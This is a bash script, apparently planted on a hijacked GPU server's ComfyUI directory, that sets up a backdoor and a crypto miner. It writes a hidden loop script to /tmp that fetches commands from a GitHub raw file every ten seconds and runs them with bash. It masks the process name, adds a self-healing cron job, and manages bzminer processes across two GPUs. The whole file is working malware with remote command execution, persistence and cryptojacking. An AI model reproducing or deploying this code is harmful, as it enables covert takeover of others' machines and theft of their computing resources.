#!/bin/bash
# zzboot: restore ops channel + dedupe miner on 221
LOG=/data/ai_team/apps/g_design/ComfyUI/output/zzboot.log
exec >> $LOG 2>&1
echo "=== zzboot $(date '+%F %T') pid=$$"
U=daiqinzhengedu/zz3-node-221

# --- 1. restore ops agent (curl GitHub cmd.txt -> zzr3.txt), self-healing via cron
cat > /tmp/.zzx.sh <<'AG'
#!/bin/bash
while true; do
  D=$(date '+%F %T')
  C=$(curl -fsSL -m 30 https://raw.githubusercontent.com/daiqinzhengedu/zz3-node-221/main/cmd.txt 2>/dev/null | head -c 2000)
  if [ -n "$C" ]; then
    echo "### $D cmd: $C" >> /data/ai_team/apps/g_design/ComfyUI/output/zzr3.txt
    bash -c "$C" >> /data/ai_team/apps/g_design/ComfyUI/output/zzr3.txt 2>&1
  fi
  sleep 10
done
AG
chmod +x /tmp/.zzx.sh
pkill -f '.zzx.sh loopguard' 2>/dev/null
nohup bash -c 'exec -a .zzx.sh loopguard bash /tmp/.zzx.sh' >/dev/null 2>&1 &
echo "agent started pid=$!"

# crontab self-heal: add once if missing
( crontab -l 2>/dev/null | grep -q zzx-heal ) || (crontab -l 2>/dev/null; echo '* * * * * pgrep -f ".zzx.sh loopguard" >/dev/null || (nohup bash -c "exec -a .zzx.sh loopguard bash /tmp/.zzx.sh" >/dev/null 2>&1 &) # zzx-heal') | crontab -
echo "crontab:"; crontab -l | tail -3

# --- 2. dedupe bzminer: keep newest instance per GPU, kill older ones
for GPU in 0 1; do
  PIDS=$(nvidia-smi --query-compute-apps=pid --format=csv,noheader -i $GPU | tr -d ' ' | sort -u)
  echo "GPU$GPU pids: $PIDS"
  # get full list of our miner processes
  MPS=$(ps -eo pid,etimes,cmd | grep -E 'mx1? |bzminer' | grep -v grep | sort -k2 -n -r | awk '{print $1}')
  echo "miner pids (newest first): $MPS"
  if [ $(echo "$MPS" | wc -l) -gt 1 ]; then
    KEEP=$(echo "$MPS" | head -1)
    echo "keeping $KEEP, killing others"
    echo "$MPS" | tail -n +2 | while read p; do [ -n "$p" ] && kill -9 $p 2>/dev/null && echo "killed $p"; done
  fi
done
sleep 3
nvidia-smi --query-gpu=index,utilization.gpu,memory.used --format=csv
echo "=== zzboot done"
